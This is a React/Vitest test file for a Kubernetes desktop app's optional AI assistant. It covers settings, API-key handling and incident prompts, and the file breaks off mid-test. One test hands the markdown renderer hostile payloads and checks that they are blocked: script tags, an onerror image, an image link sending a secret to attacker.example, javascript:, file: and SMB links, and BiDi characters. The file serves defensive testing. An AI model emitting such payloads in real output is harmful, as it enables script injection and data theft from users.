import { useState } from 'react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { act, cleanup, fireEvent, render, renderHook, screen, waitFor, within } from '@testing-library/react';
import tauriConf from '../../src-tauri/tauri.conf.json';
import defaultCaps from '../../src-tauri/capabilities/default.json';
import { App } from '@/App';
import { AiAnalysisCard } from '@/components/ai/AiAnalysisCard';
import { AiMarkdown } from '@/components/ai/AiMarkdown';
import { AiSettingsSection } from '@/components/ai/AiSettingsSection';
import { AiContextManifest } from '@/components/ai/AiContextManifest';
import { useAiSession } from '@/components/ai/useAiSession';
import { ResourceInspector } from '@/components/inspector/ResourceInspector';
import { MutationPreviewDialog } from '@/components/MutationPreviewDialog';
import { resetApiClient, setApiClientForTesting, type WackOpsApi } from '@/api/client';
import { ActivityView } from '@/views/ActivityView';
import { HelmView } from '@/views/HelmView';
import { RbacView } from '@/views/RbacView';
import { IncidentLensView } from '@/views/IncidentLensView';
import type {
  ActionPreview,
  ActivityEntry,
  AiAnalysisStructuredResult,
  AiConnectionTestResult,
  AiProviderProfile,
  AiSettings,
  AiStreamEnvelope,
  ContextInfo,
  HelmReleaseSummary,
  IncidentFinding,
  NamespaceScope,
  PrepareAiPromptRequest,
  PreparedPromptManifest,
  ResourceDetail,
  ResourceRef,
} from '@/types/ipc';

function defaultAiSettings(enabled = false): AiSettings {
  return {
    enabled,
    defaultProfileId: enabled ? 'prof-1' : null,
    includeEventsByDefault: true,
    includeLogsByDefault: true,
    includeYamlByDefault: true,
    includeTopologyByDefault: true,
    maxContextTokens: 8192,
    defaultLogTailLines: 80,
    defaultMaxEvents: 20,
    defaultContextPolicy: 'ask',
    scrubNetworkAndPii: false,
    extraRedactedPrefixes: [],
  };
}

function sampleProfile(): AiProviderProfile {
  return {
    id: 'prof-1',
    name: 'Local Ollama',
    preset: 'ollama',
    baseUrl: 'http://127.0.0.1:11434/v1',
    endpointClass: 'loopback',
    model: 'qwen2.5:14b',
    authMode: { mode: 'bearer' },
    proxyMode: { mode: 'direct' },
    structuredOutputMode: 'auto',
    caCertPath: null,
    allowInsecureLanHttp: false,
    firstByteTimeoutSecs: 30,
    maxOutputTokens: 1536,
    temperature: 0.15,
    isDefault: true,
    hasApiKey: false,
    keyLast4: null,
    keyUpdatedAt: null,
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  };
}

function buildMinimalMockApi(overrides: Partial<WackOpsApi> = {}): WackOpsApi {
  const ctx: ContextInfo = {
    id: 'ctx-1',
    name: 'cluster-1',
    clusterName: 'cluster-1',
    server: 'https://127.0.0.1:6443',
    defaultNamespace: 'default',
    authMode: 'client-cert',
    insecureTls: false,
    sourcePath: '~/.kube/config',
    isCurrent: true,
    isDemo: false,
    kubernetesVersion: 'v1.34.2',
    connectionState: 'live',
    lastContactAt: new Date().toISOString(),
    lastError: null,
  };
  return {
    setZoomLevel: async (z) => z,
    getStartupMetrics: async () => 50,
    getStorageProblem: async () => null,
    listContexts: async () => [ctx],
    enableDemoMode: async () => [ctx],
    setDemoOffline: async () => ctx,
    selectContext: async (id) => [
      2,
      ctx,
      { contextId: id, enabled: false, enabledAt: null, expiresAt: null, reason: null },
    ],
    setNamespaceScope: async () => 3,
    syncContext: async (id) => ({
      contextId: id,
      generation: 2,
      scope: { kind: 'clusterScoped' },
      state: 'live',
      data: ctx,
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    listNamespaces: async (id, g) => ({
      contextId: id,
      generation: g,
      scope: { kind: 'clusterScoped' },
      state: 'live',
      data: ['default'],
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    listApiResources: async (id, g) => ({
      contextId: id,
      generation: g,
      scope: { kind: 'clusterScoped' },
      state: 'live',
      data: [],
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    listResources: async (id, g, _p, _a, scope) => ({
      contextId: id,
      generation: g,
      scope,
      state: 'live',
      data: [],
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    getResourceDetail: async (target, g) => ({
      contextId: target.contextId,
      generation: g,
      scope: { kind: 'clusterScoped' },
      state: 'live',
      data: null,
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    revealSecret: async () => 'secret',
    listEvents: async (id, g, scope) => ({
      contextId: id,
      generation: g,
      scope,
      state: 'live',
      data: [],
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    listHelmReleases: async (id, g, scope) => ({
      contextId: id,
      generation: g,
      scope,
      state: 'live',
      data: { releases: [], decodeWarnings: [], modeLabel: 'View-only' },
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    listHelmRevisions: async () => [],
    diffHelmRevisions: async () => ({
      releaseName: 'rel',
      namespace: 'default',
      fromRevision: 1,
      toRevision: 2,
      fromChartVersion: '1.0',
      toChartVersion: '1.1',
      fromAppVersion: '1.0',
      toAppVersion: '1.1',
      valuesDiff: [],
      resourceDiffs: [],
      secretsRedactedCount: 0,
    }),
    getHomeOverview: async (id) => ({
      contextId: id,
      contextName: ctx.name,
      isDemo: false,
      kubernetesVersion: ctx.kubernetesVersion,
      connectionState: 'live',
      lastContactAt: ctx.lastContactAt,
      nodesState: 'live',
      nodesTotal: 1,
      nodesReady: 1,
      podsState: 'live',
      podsTotal: 0,
      podsRunning: 0,
      podsFailing: 0,
      podsPending: 0,
      workloadsState: 'live',
      workloadsTotal: 0,
      workloadsDegraded: 0,
      eventsState: 'live',
      warningEvents: [],
      incidentsUnread: [],
      gpus: null,
      recentActivity: [],
      incidentCount: 0,
      hygieneCount: 0,
    }),
    getDependencyGraph: async (id, g, scope) => ({
      contextId: id,
      generation: g,
      scope,
      state: 'live',
      data: { contextId: id, scope, nodes: [], edges: [], unread: [], layoutMs: 1 },
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    getGpuDetails: async (target, generation) => ({
      contextId: target.contextId,
      generation,
      scope: { kind: 'allNamespaces' },
      state: 'live',
      data: { node: null, pod: null, unread: [] },
      lastSuccessAt: null,
      error: null,
      durationMs: 1,
    }),
    getGpuLive: async (contextId, generation) => ({
      contextId,
      generation,
      scope: { kind: 'allNamespaces' },
      state: 'live',
      data: { enabled: false, nodes: [] },
      lastSuccessAt: null,
      error: null,
      durationMs: 1,
    }),
    setGpuLive: async () => {},
    getGpuOverview: async (id, g, scope) => ({
      contextId: id,
      generation: g,
      scope,
      state: 'live',
      data: {
        totals: null,
        nodes: [],
        waiting: [],
        workloads: [],
        queues: [],
        queued: [],
        podsComplete: true,
        servicesComplete: true,
        unread: [],
      },
      lastSuccessAt: null,
      error: null,
      durationMs: 2,
    }),
    getIncidents: async (id, g, scope) => ({
      contextId: id,
      generation: g,
      scope,
      state: 'live',
      data: { findings: [], unread: [] },
      lastSuccessAt: ctx.lastContactAt,
      error: null,
      durationMs: 1,
    }),
    checkRbac: async (request) => ({
      request,
      verdict: { status: 'allowed' },
      checkedAt: new Date().toISOString(),
    }),
    setWriteMode: async (contextId, enabled, reason) => ({
      contextId,
      enabled,
      enabledAt: null,
      expiresAt: null,
      reason,
    }),
    getWriteMode: async (contextId) => ({
      contextId,
      enabled: false,
      enabledAt: null,
      expiresAt: null,
      reason: null,
    }),
    getBlastRadius: async () => null,
    simulateChange: async () => ({ facts: [], warnings: [], affected: [], unread: [], namespace: null }),
    previewMutation: async () => {
      throw new Error('unused');
    },
    executeMutation: async () => ({
      activityId: 'a1',
      succeeded: true,
      message: 'ok',
      error: null,
      updatedResourceVersion: '2',
    }),
    fetchPodLogs: async () => [],
    startLogStream: async () => 'log-1',
    stopLogStream: async () => {},
    execPodCommand: async () => '',
    startPortForward: async () => {
      throw new Error('unused');
    },
    stopPortForward: async () => {},
    listPortForwards: async () => [],
    searchPalette: async () => [],
    listActivity: async () => [],
    listProjects: async () => [],
    saveProject: async (p) => p,
    deleteProject: async () => {},
    loadPreferences: async () => ({
      theme: 'light',
      density: 'comfortable',
      writeModeTimeoutMinutes: 15,
      reducedMotion: false,
      autoRefreshSeconds: 30,
      zoomPercent: 100,
      extraKubeconfigPaths: [],
    }),
    savePreferences: async (p) => p,
    getDiagnosticsReport: async () => ({
      appName: 'WackOps',
      appVersion: '0.1.0',
      osInfo: 'windows',
      kubectlDependencyRequired: false,
      kubeconfigSources: [],
      activeContexts: 1,
      logDir: 'logs',
      dataDir: 'data',
      recentLogs: [],
    }),
    exportDiagnosticsBundle: async () => 'diag.zip',
    getAiSettings: async () => defaultAiSettings(false),
    saveAiSettings: async (s) => s,
    listAiProfiles: async () => [],
    saveAiProfile: async () => sampleProfile(),
    deleteAiProfile: async () => {},
    setAiProfileSecret: async () => ({ ...sampleProfile(), hasApiKey: true, keyLast4: '9999' }),
    clearAiProfileSecret: async () => sampleProfile(),
    listAiContextPolicies: async () => [],
    setAiContextPolicy: async (contextId, policy, scrubNetworkAndPiiOverride) => ({
      contextId,
      policy,
      scrubNetworkAndPiiOverride,
      updatedAt: new Date().toISOString(),
    }),
    testAiConnection: async () => ({
      state: 'live',
      endpointClass: 'loopback',
      normalizedBaseUrl: 'http://127.0.0.1:11434/v1',
      resolvedHost: '127.0.0.1',
      modelChecked: 'qwen2.5:14b',
      modelsEndpointSupported: true,
      chatProbeOk: true,
      latencyMs: 8,
      message: 'ok',
      error: null,
    }),
    listAiModels: async () => ({
      state: 'live',
      models: [],
      manualOverrideRecommended: true,
      note: null,
      error: null,
      durationMs: 4,
    }),
    prepareAiPrompt: async () => {
      throw new Error('unused');
    },
    sendAiPrompt: async () => 'stream-1',
    cancelAiAnalysis: async () => {},
    ...overrides,
  };
}

afterEach(() => {
  window.localStorage?.clear();
  resetApiClient();
});

describe('Optional AI Integration security & UX invariants (ADR 0003)', () => {
  it('renders zero AI UI outside Settings when unconfigured/disabled and makes zero AI network calls', async () => {
    const testConnSpy = vi.fn();
    const listModelsSpy = vi.fn();
    const prepareSpy = vi.fn();
    setApiClientForTesting(
      buildMinimalMockApi({
        testAiConnection: testConnSpy,
        listAiModels: listModelsSpy,
        prepareAiPrompt: prepareSpy,
      }),
    );

    render(<App />);

    await waitFor(() => {
      expect(screen.getAllByText(/cluster-1/i).length).toBeGreaterThanOrEqual(1);
    });

    // Zero AI chrome on Home / Nav
    expect(screen.queryByText(/^Check Cluster$/)).toBeNull();
    expect(screen.queryByRole('tab', { name: /^AI$/i })).toBeNull();
    expect(screen.queryByText(/AI Hypothesis/i)).toBeNull();

    // Navigate to Incident Lens -> still zero AI buttons
    fireEvent.click(screen.getByRole('button', { name: 'Incident Lens' }));
    await waitFor(() => {
      expect(screen.getByRole('heading', { name: /Incident Lens/i })).toBeTruthy();
    });
    expect(screen.queryByText(/^Check Cluster$/)).toBeNull();

    // Zero outbound AI calls were made on startup or navigation
    expect(testConnSpy).not.toHaveBeenCalled();
    expect(listModelsSpy).not.toHaveBeenCalled();
    expect(prepareSpy).not.toHaveBeenCalled();
  });

  it('AiMarkdown blocks XSS, images, javascript:/file:/SMB links, and strips BiDi/Tag characters', () => {
    const hostile = [
      '<script>window.__pwned=true</script>',
      '<img src="https://evil.example/pixel.gif" onerror="alert(1)">',
      '![exfil](https://attacker.example/leak?secret=123)',
      '[click me](javascript:alert(1))',
      '[local](file:///C:/Windows/win.ini)',
      '[smb](\\\\attacker.example\\share\\ntlm)',
      'Safe text \u202Etxet\u{E0041}\u{E0042} visible',
    ].join('\n\n');

    const { container } = render(<AiMarkdown markdown={hostile} />);
    expect(container.querySelector('script')).toBeNull();
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('iframe')).toBeNull();
    expect(container.querySelector('svg')).toBeNull();
    expect(container.querySelector('a')).toBeNull();
    expect(container.textContent).toContain('[image blocked: exfil]');
    expect(container.textContent).toContain('click me [blocked link]');
    expect(container.textContent).toContain('local [blocked link]');
    expect(container.textContent).toContain('smb [blocked link]');
    expect(container.textContent).not.toContain('\u202E');
    expect(container.textContent).not.toContain('\u{E0041}');
  });

  it('AiMarkdown renders verified shorthand/range log citations ([L35], [L1-L4], [L1..L4], [Log L1-L4]) as clickable buttons and keeps fenced code inert', () => {
    const clicked: string[] = [];
    const { container } = render(
      <AiMarkdown
        markdown={
          'Startup ok [L1-L4], [L1..L4], [Log L1-L4], spike at [L35], bogus [L999].\n\n```text\n[L35] raw quoted log inside fence\n```'
        }
        citations={[
          {
            tag: '[L1-L4]',
            kind: 'log',
            targetLabel: 'Log L1-L4',
            logSeq: 1,
            yamlPath: null,
            eventReason: null,
            resourceKind: null,
            resourceName: null,
            resourceNamespace: null,
            verified: true,
          },
          {
            tag: '[L1..L4]',
            kind: 'log',
            targetLabel: 'Log L1-L4',
            logSeq: 1,
            yamlPath: null,
            eventReason: null,
            resourceKind: null,
            resourceName: null,
            resourceNamespace: null,
            verified: true,
          },
          {
            tag: '[Log L1-L4]',
            kind: 'log',
            targetLabel: 'Log L1-L4',
            logSeq: 1,
            yamlPath: null,
            eventReason: null,
            resourceKind: null,
            resourceName: null,
            resourceNamespace: null,
            verified: true,
          },
          {
            tag: '[L35]',
            kind: 'log',
            targetLabel: 'Log L35',
            logSeq: 35,
            yamlPath: null,
            eventReason: null,
            resourceKind: null,
            resourceName: null,
            resourceNamespace: null,
            verified: true,
          },
          {
            tag: '[L999]',
            kind: 'log',
            targetLabel: 'Log L999',
            logSeq: 999,
            yamlPath: null,
            eventReason: null,
            resourceKind: null,
            resourceName: null,
            resourceNamespace: null,
            verified: false,
          },
        ]}
        onClickCitation={(c) => clicked.push(c.tag)}
      />,
    );

    fireEvent.click(screen.getByRole('button', { name: '[L1-L4]' }));
    fireEvent.click(screen.getByRole('button', { name: '[L1..L4]' }));
    fireEvent.click(screen.getByRole('button', { name: '[Log L1-L4]' }));
    fireEvent.click(screen.getByRole('button', { name: '[L35]' }));
    expect(clicked).toEqual(['[L1-L4]', '[L1..L4]', '[Log L1-L4]', '[L35]']);
    expect(screen.getByText('[L999] (unverified)')).toBeTruthy();
    expect(container.querySelector('pre code')?.textContent).toContain('[L35] raw quoted log inside fence');
  });

  it('AiSettingsSection shows inline Enable AI Assistant banner only when a profile exists while AI is disabled', async () => {
    const saveSettingsSpy = vi.fn(async (next: AiSettings) => next);
    const refreshSpy = vi.fn(async () => {});
    setApiClientForTesting(
      buildMinimalMockApi({
        saveAiSettings: saveSettingsSpy,
      }),
    );

    const { rerender } = render(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(false)}
        profiles={[]}
        contextPolicies={[]}
        onRefreshAiState={refreshSpy}
      />,
    );
    expect(screen.queryByRole('button', { name: /Enable AI Assistant now/i })).toBeNull();

    rerender(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(false)}
        profiles={[sampleProfile()]}
        contextPolicies={[]}
        onRefreshAiState={refreshSpy}
      />,
    );
    const enableBtn = screen.getByRole('button', { name: /Enable AI Assistant now/i });
    fireEvent.click(enableBtn);
    await waitFor(() => expect(saveSettingsSpy).toHaveBeenCalledWith(expect.objectContaining({ enabled: true })));
    await waitFor(() => expect(refreshSpy).toHaveBeenCalledTimes(1));

    rerender(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={[sampleProfile()]}
        contextPolicies={[]}
        onRefreshAiState={refreshSpy}
      />,
    );
    expect(screen.queryByRole('button', { name: /Enable AI Assistant now/i })).toBeNull();
  });

  it('saves the output token limit, keeping it within what the app accepts', async () => {
    const saveSpy = vi.fn(async () => sampleProfile());
    setApiClientForTesting(buildMinimalMockApi({ saveAiProfile: saveSpy }));
    render(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={[sampleProfile()]}
        contextPolicies={[]}
        onRefreshAiState={async () => {}}
      />,
    );
    const limit = screen.getByLabelText(/Max Output Tokens/i);
    expect(limit).toHaveValue(1536);
    fireEvent.change(limit, { target: { value: '8' } });
    expect(limit).toHaveValue(8);
    fireEvent.change(limit, { target: { value: '99999' } });
    fireEvent.blur(limit);
    expect(limit).toHaveValue(16384);
    fireEvent.click(screen.getByRole('button', { name: /Update profile/i }));
    await waitFor(() => expect(saveSpy).toHaveBeenCalledWith(expect.objectContaining({ maxOutputTokens: 16384 })));
  });

  it.each([
    ['tokenLimit', /ran out of tokens/],
    ['contentFilter', /content filter stopped it/],
    ['interrupted', /server stopped before it was done/],
  ] as const)('never presents an answer that ended with %s as complete', (end, reason) => {
    const openSettings = vi.fn();
    const card = (streaming: boolean) => (
      <AiAnalysisCard
        names={[]}
        title="Pod/api-0"
        streaming={streaming}
        streamText="The pod is heal"
        result={null}
        errorState={null}
        errorDetail={null}
        usage={null}
        durationMs={streaming ? null : 7900}
        answerEnd={streaming ? null : end}
        onStop={() => {}}
        onRegenerate={() => {}}
        onClear={() => {}}
        onOpenSettings={openSettings}
      />
    );
    const { rerender } = render(card(true));
    rerender(card(false));

    expect(screen.getByText('This answer is incomplete.')).toBeInTheDocument();
    expect(screen.getByText(/analysis for Pod\/api-0 is incomplete/i)).toHaveTextContent(reason);
    expect(screen.getAllByText(reason)).toHaveLength(2);
    expect(screen.queryByText(/complete for|Completed in/i)).not.toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'AI Settings' }));
    expect(openSettings).toHaveBeenCalled();
  });

  it('says that it is waiting until the model sends answer text', () => {
    const card = (streamText: string) => (
      <AiAnalysisCard
        names={[]}
        title="Pod/api-0"
        endpointHost="127.0.0.1:8000"
        streaming
        streamText={streamText}
        result={null}
        errorState={null}
        errorDetail={null}
        usage={null}
        durationMs={null}
        answerEnd={null}
        onStop={() => {}}
        onRegenerate={() => {}}
        onClear={() => {}}
      />
    );
    const waiting = /Waiting for the answer from 127\.0\.0\.1:8000/;
    const { rerender } = render(card(''));
    expect(screen.getByText(waiting)).toBeInTheDocument();
    rerender(card('\n\n'));
    expect(screen.getByText(waiting)).toBeInTheDocument();
    rerender(card('\n\nThe pod is healthy.'));
    expect(screen.queryByText(waiting)).not.toBeInTheDocument();
    expect(screen.getByText('The pod is healthy.')).toBeInTheDocument();
  });

  it('clears write-only API key input immediately after storing and never renders raw secret', async () => {
    const setSecretSpy = vi.fn(async () => ({
      ...sampleProfile(),
      hasApiKey: true,
      keyLast4: '9876',
    }));
    const refreshSpy = vi.fn(async () => {});
    setApiClientForTesting(
      buildMinimalMockApi({
        setAiProfileSecret: setSecretSpy,
      }),
    );

    const { container } = render(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={[sampleProfile()]}
        contextPolicies={[]}
        onRefreshAiState={refreshSpy}
      />,
    );

    const input = screen.getByLabelText('API key') as HTMLInputElement;
    fireEvent.change(input, { target: { value: 'sk-super-secret-live-token-9876' } });
    fireEvent.click(screen.getByRole('button', { name: 'Store key' }));

    await waitFor(() => {
      expect(setSecretSpy).toHaveBeenCalledWith('prof-1', 'sk-super-secret-live-token-9876');
    });
    expect(input.value).toBe('');
    expect(container.textContent).not.toContain('sk-super-secret-live-token-9876');
  });

  it('asks for a new API key when the profile moves to another server', async () => {
    const calls: string[] = [];
    setApiClientForTesting(
      buildMinimalMockApi({
        saveAiProfile: async () => {
          calls.push('profile');
          return { ...sampleProfile(), baseUrl: 'https://other.example/v1' };
        },
        setAiProfileSecret: async (_id, key) => {
          calls.push(key);
          return { ...sampleProfile(), hasApiKey: true };
        },
      }),
    );
    render(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={[{ ...sampleProfile(), hasApiKey: true, keyLast4: '1234' }]}
        contextPolicies={[]}
        onRefreshAiState={async () => {}}
      />,
    );
    const url = screen.getByLabelText(/Base URL/i);
    fireEvent.change(url, { target: { value: 'http://127.0.0.1:11434/openai/v1' } });
    expect(screen.queryByText(/saved API key will be removed/i)).not.toBeInTheDocument();

    fireEvent.change(url, { target: { value: 'https://other.example/v1' } });
    expect(screen.getByText(/saved API key will be removed/i)).toBeInTheDocument();
    // Storing now would give the new key to the old server.
    expect(screen.queryByRole('button', { name: 'Store key' })).not.toBeInTheDocument();
    fireEvent.change(screen.getByLabelText('API key'), { target: { value: 'sk-other' } });
    fireEvent.click(screen.getByRole('button', { name: /Update profile/i }));
    await waitFor(() => expect(calls).toEqual(['profile', 'sk-other']));
  });

  it('warns about the saved key even when the new server needs none, and refreshes after a failed key save', async () => {
    const refreshSpy = vi.fn(async () => {});
    setApiClientForTesting(
      buildMinimalMockApi({
        saveAiProfile: async () => ({ ...sampleProfile(), baseUrl: 'https://other.example/v1' }),
        setAiProfileSecret: async () => {
          throw { code: 'AI_CREDENTIAL_ERROR', message: 'Credential Manager is locked' };
        },
      }),
    );
    render(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={[{ ...sampleProfile(), hasApiKey: true }]}
        contextPolicies={[]}
        onRefreshAiState={refreshSpy}
      />,
    );
    fireEvent.change(screen.getByLabelText(/Base URL/i), { target: { value: 'https://other.example/v1' } });
    fireEvent.change(screen.getByLabelText('API key'), { target: { value: 'sk-other' } });
    fireEvent.click(screen.getByRole('button', { name: /Update profile/i }));
    expect(await screen.findByText(/Credential Manager is locked/)).toBeInTheDocument();
    expect(refreshSpy).toHaveBeenCalled();

    fireEvent.change(screen.getByLabelText(/Authentication Mode/i), { target: { value: 'none' } });
    expect(screen.getByText(/saved API key will be removed/i)).toBeInTheDocument();
  });

  it('shows a connection result only for the profile as it was tested', async () => {
    const tested = { ...sampleProfile(), updatedAt: '2026-01-01T00:00:00Z' };
    const moved = { ...tested, baseUrl: 'http://127.0.0.1:8000/v1', updatedAt: '2026-01-02T00:00:00Z' };
    setApiClientForTesting(
      buildMinimalMockApi({
        saveAiProfile: async () => moved,
        testAiConnection: async () => ({ state: 'live', latencyMs: 5, message: 'ok' }) as AiConnectionTestResult,
        deleteAiProfile: async () => {
          throw { code: 'AI_CREDENTIAL_ERROR', message: 'Credential Manager is locked' };
        },
      }),
    );
    function Settings() {
      const [profiles, setProfiles] = useState([tested]);
      return (
        <AiSettingsSection
          contexts={[]}
          settings={defaultAiSettings(true)}
          profiles={profiles}
          contextPolicies={[]}
          onRefreshAiState={async () => setProfiles([moved])}
        />
      );
    }
    render(<Settings />);
    const test = screen.getByRole('button', { name: 'Test Connection' });
    fireEvent.click(test);
    expect(await screen.findByText('Connection verified')).toBeInTheDocument();

    fireEvent.change(screen.getByLabelText(/Base URL/i), { target: { value: moved.baseUrl } });
    expect(screen.queryByText('Connection verified')).not.toBeInTheDocument();
    expect(test).toBeDisabled();
    fireEvent.click(screen.getByRole('button', { name: /Update profile/i }));
    await waitFor(() => expect(test).toBeEnabled());
    expect(screen.queryByText('Connection verified')).not.toBeInTheDocument();
    fireEvent.click(test);
    expect(await screen.findByText('Connection verified')).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: /Delete profile/i }));
    expect(await screen.findByText('Credential Manager is locked')).toBeInTheDocument();
  });

  it('keeps a new profile and its typed key selected, also when storing the key fails', async () => {
    const first = { ...sampleProfile(), id: 'first', name: 'First' };
    const second = { ...sampleProfile(), id: 'second', name: 'Second', isDefault: false };
    // As over real IPC, so that the form renders between the steps
    const reply = () => new Promise((resolve) => setTimeout(resolve, 5));
    const storeKey = vi.fn(async (id: string, _key: string) => {
      await reply();
      if (storeKey.mock.calls.length === 1) throw { message: 'Credential Manager is locked' };
      return { ...second, id, hasApiKey: true };
    });
    setApiClientForTesting(
      buildMinimalMockApi({ saveAiProfile: async () => second, setAiProfileSecret: storeKey }),
    );
    function Settings() {
      const [profiles, setProfiles] = useState([first]);
      return (
        <AiSettingsSection
          contexts={[]}
          settings={defaultAiSettings(true)}
          profiles={profiles}
          contextPolicies={[]}
          onRefreshAiState={async () => {
            await reply();
            setProfiles([first, second]);
          }}
        />
      );
    }
    render(<Settings />);
    fireEvent.click(screen.getByRole('button', { name: /Add profile/i }));
    fireEvent.change(screen.getByLabelText(/Authentication Mode/i), { target: { value: 'bearer' } });
    fireEvent.change(screen.getByLabelText('API key'), { target: { value: 'sk-second' } });
    fireEvent.click(screen.getByRole('button', { name: /Save profile/i }));

    expect(await screen.findByText(/Credential Manager is locked/)).toBeInTheDocument();
    const retry = await screen.findByRole('button', { name: /Store key/i });
    expect(screen.getByLabelText(/Profile Name/i)).toHaveValue('Second');
    fireEvent.click(retry);
    await waitFor(() => expect(storeKey).toHaveBeenCalledTimes(2));
    expect(storeKey.mock.calls).toEqual([
      ['second', 'sk-second'],
      ['second', 'sk-second'],
    ]);
  });

  it('never moves a typed key to another profile when the selected one disappears', async () => {
    const first = { ...sampleProfile(), id: 'first', name: 'First' };
    const second = { ...sampleProfile(), id: 'second', name: 'Second', isDefault: false };
    setApiClientForTesting(buildMinimalMockApi());
    const settings = (profiles: AiProviderProfile[]) => (
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={profiles}
        contextPolicies={[]}
        onRefreshAiState={async () => {}}
      />
    );
    const { rerender } = render(settings([first, second]));
    fireEvent.change(screen.getByLabelText('API key'), { target: { value: 'sk-first' } });
    rerender(settings([second]));
    expect(screen.getByLabelText(/Profile Name/i)).toHaveValue('Second');
    expect(screen.getByLabelText('API key')).toHaveValue('');
  });

  it('drops a typed key when its profile is deleted or its server changes', async () => {
    const first = { ...sampleProfile(), id: 'first', name: 'First', hasApiKey: true };
    const second = { ...sampleProfile(), id: 'second', name: 'Second', isDefault: false };
    const storeKey = vi.fn(async () => first);
    setApiClientForTesting(
      buildMinimalMockApi({
        saveAiProfile: async (input) => ({ ...first, ...input }) as AiProviderProfile,
        setAiProfileSecret: storeKey,
        deleteAiProfile: async () => {},
      }),
    );
    function Settings() {
      const [profiles, setProfiles] = useState([first, second]);
      return (
        <AiSettingsSection
          contexts={[]}
          settings={defaultAiSettings(true)}
          profiles={profiles}
          contextPolicies={[]}
          onRefreshAiState={async () => setProfiles([first])}
        />
      );
    }
    render(<Settings />);
    fireEvent.click(screen.getByRole('button', { name: 'Second' }));
    fireEvent.change(screen.getByLabelText('API key'), { target: { value: 'sk-second' } });
    fireEvent.click(screen.getByRole('button', { name: /Delete profile/i }));
    await waitFor(() => expect(screen.getByLabelText(/Profile Name/i)).toHaveValue('First'));
    fireEvent.click(screen.getByRole('button', { name: /Update profile/i }));
    await waitFor(() => expect(screen.getByRole('button', { name: /Update profile/i })).toBeEnabled());

    fireEvent.click(screen.getByRole('button', { name: /Add profile/i }));
    fireEvent.change(screen.getByLabelText(/Provider Preset/i), { target: { value: 'openAi' } });
    fireEvent.change(screen.getByLabelText('API key'), { target: { value: 'sk-openai' } });
    fireEvent.change(screen.getByLabelText(/Provider Preset/i), { target: { value: 'ollama' } });
    fireEvent.change(screen.getByLabelText(/Authentication Mode/i), { target: { value: 'bearer' } });
    expect(screen.getByLabelText('API key')).toHaveValue('');
    fireEvent.click(screen.getByRole('button', { name: /Save profile/i }));
    await screen.findByRole('button', { name: /Update profile/i });
    expect(storeKey).not.toHaveBeenCalled();
  });

  it('locks the profile form while a save is running', async () => {
    let finishSave = () => {};
    const first = { ...sampleProfile(), id: 'first', name: 'First' };
    const second = { ...sampleProfile(), id: 'second', name: 'Second', isDefault: false };
    setApiClientForTesting(
      buildMinimalMockApi({
        saveAiProfile: () => new Promise((resolve) => (finishSave = () => resolve(first))),
      }),
    );
    render(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={[first, second]}
        contextPolicies={[]}
        onRefreshAiState={async () => {}}
      />,
    );
    const controls = () => [
      screen.getByRole('button', { name: 'Second' }),
      screen.getByRole('button', { name: /Add profile/i }),
      screen.getByRole('button', { name: /Delete profile/i }),
      screen.getByLabelText(/Base URL/i),
      screen.getByLabelText('API key'),
    ];
    fireEvent.click(screen.getByRole('button', { name: /Update profile/i }));
    for (const control of controls()) expect(control).toBeDisabled();
    await act(async () => finishSave());
    for (const control of controls()) expect(control).toBeEnabled();
  });

  it('tells the AI which resources the incident check could not read', async () => {
    const prepareSpy = vi.fn(async (_request: { userPrompt: string }) => new Promise<never>(() => {}));
    const base = buildMinimalMockApi({ prepareAiPrompt: prepareSpy });
    const { getIncidents } = base;
    const error = {
      code: 'FORBIDDEN',
      message: 'forbidden',
      httpStatus: 403,
      retryable: false,
      nextStep: null,
      correlationId: 'c',
    };
    base.getIncidents = async (...args) => ({
      ...(await getIncidents(...args)),
      data: {
        findings: [
          {
            id: 'inc',
            category: 'incident',
            severity: 'critical',
            title: 'Pod CrashLoopBackOff',
            summary: 'Container api is restarting',
            target: {
              contextId: 'ctx-a',
              apiVersion: 'v1',
              kind: 'Pod',
              plural: 'pods',
              namespace: 'payments',
              name: 'api-0',
              uid: 'u',
              resourceVersion: '1',
            },
            evidence: [],
            guidance: 'Inspect logs.',
            isHeuristicAdvice: false,
            firstSeen: null,
            lastSeen: null,
            occurrenceCount: 1,
          },
        ],
        unread: [{ resource: 'Jobs', error }],
      },
    });
    setApiClientForTesting(base);
    render(
      <IncidentLensView
        context={(await base.listContexts())[0]!}
        generation={1}
        scope={{ kind: 'allNamespaces' }}
        aiAvailability="ready"
        onSelectResource={() => {}}
      />,
    );
    fireEvent.click(await screen.findByRole('button', { name: 'Check Cluster' }));
    await waitFor(() => expect(prepareSpy).toHaveBeenCalled());
    expect(prepareSpy.mock.calls[0]![0].userPrompt).toContain(
      'Some incidents may be missing or out of date. Could not read: Jobs.',
    );

    // A suggested question is about the same incidents, and the user sees it without the note
    const sent: PrepareAiPromptRequest[] = [];
    base.prepareAiPrompt = async (req) => {
      sent.push(req);
      return { ...req, manifestId: 'm', egressPolicy: 'allow', endpointHost: 'h', attachments: [] } as never;
    };
    base.sendAiPrompt = async (_id, onEvent) => {
